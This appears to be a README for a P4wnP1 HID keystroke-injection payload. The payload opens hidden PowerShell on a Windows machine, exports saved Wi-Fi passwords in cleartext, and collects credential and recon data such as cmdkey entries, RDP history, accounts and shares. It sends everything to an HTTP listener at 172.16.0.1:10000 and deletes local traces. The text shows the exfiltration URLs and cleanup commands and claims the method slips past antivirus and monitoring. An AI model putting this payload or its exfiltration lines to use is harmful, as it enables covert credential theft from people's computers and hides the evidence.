## Exfiltrating Data via HTTP Server on Port 10000

This HIDScript is designed to exfiltrate cleartext WLAN passwords and a variety of other system information from a Windows target using PowerShell. The collected data is URL-encoded and transmitted to a simple HTTP server running on the P4wnP1 device.

Before using the script, make sure a server is listening on port 10000:

```bash
python3 server.py  # or use your own HTTP listener
```

### What the Script Does
The script opens a hidden PowerShell instance and performs the **following actions**:

* Exports all saved WLAN profiles in cleartext using netsh wlan export profile key=clear.
* Reads and URL-encodes each XML profile file.
* Sends each encoded file to the HTTP server via:
    - http://172.16.0.1:10000/?datei=recon.html&data=<ENCODED_CONTENT>
* Deletes the local XML files after successful upload.
*Collects and exfiltrates additional system information:
    - whoami, hostname, and full ipconfig
    - Installed OS info (Win32_OperatingSystem)
    - Mapped network drives and cmdkey entries
    - RDP history from registry
    - Recently opened files
    - Autostart programs
    - Internet Explorer typed URLs
    - Local user accounts
    - Shared folders (SMB shares)
* All data is sent in a similar manner using PowerShell's Invoke-WebRequest.

### Customizing the Destination File
The ?datei= parameter allows you to control the name of the target file on the server.

For example, the following URL:

```powershell
$url = 'http://172.16.0.1:10000/?datei=wlan.txt&data=' + $encoded
```
…would result in the server saving the data to wlan.txt.

You can adapt this dynamically for different types of recon data:

```powershell
datei=recon.html         # General recon
datei=wlan.html          # WLAN credentials
datei=rdp.html           # RDP session history
datei=systeminfo.html    # Host and OS info
```

After transmission, erase the data:

```powershell
Remove-Item $_.FullName -Force
```

This way to exfiltrate is a good alternativ. You dont need any storage or internet connection. You can exfiltrate the data without bypassing any antivir oder monitoring system. Its no problem if massstorage is disabled by Device-Managment.

## Summary
This payload demonstrates how to:

* Use PowerShell to gather valuable recon data
* Encode and transmit it via HTTP
* Clean up artifacts to minimize traces
* Leverage a flexible server-side endpoint that separates data into logically named files

This approach is especially useful for stealthy, one-way data exfiltration via HID on isolated or tightly monitored environments.